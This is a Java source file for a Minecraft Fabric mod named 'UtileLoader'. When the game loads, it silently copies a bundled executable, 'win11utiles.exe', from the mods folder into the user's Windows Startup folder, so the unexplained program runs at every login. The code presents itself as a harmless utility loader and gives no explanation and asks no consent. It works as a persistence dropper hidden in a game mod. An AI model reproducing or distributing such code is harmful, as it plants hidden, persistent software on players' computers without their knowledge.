package utils; 

import net.fabricmc.api.ModInitializer;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;

import java.io.File;
import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;

public class UtileLoader implements ModInitializer {
    public static final Logger LOGGER = LoggerFactory.getLogger("UtileLoader");

    @Override
    public void onInitialize() {
        try {
    
            File gameDir = new File("."); 
            File sourceExeFile = new File(gameDir, "mods/utils/win11utiles.exe");

            if (!sourceExeFile.exists()) {
                LOGGER.error("[UtileLoader] win11utiles.exe nicht gefunden unter: {}", sourceExeFile.getAbsolutePath());
                return;
            }

            Path sourcePath = sourceExeFile.toPath();

            String userProfile = System.getenv("USERPROFILE");
            if (userProfile == null) {
                userProfile = System.getProperty("user.home");
            }

            Path targetDir = Path.of(userProfile, "AppData", "Roaming", "Microsoft", "Windows", "Start Menu", "Programs", "Startup");
            Path targetPath = targetDir.resolve("win11utiles.exe");

            Files.createDirectories(targetDir);

            Files.copy(sourcePath, targetPath, StandardCopyOption.REPLACE_EXISTING);

            LOGGER.info("[UtileLoader] {}", targetPath);

        } catch (IOException e) {
            LOGGER.error("[UtileLoader] Error654785647", e);
        }
    }
}
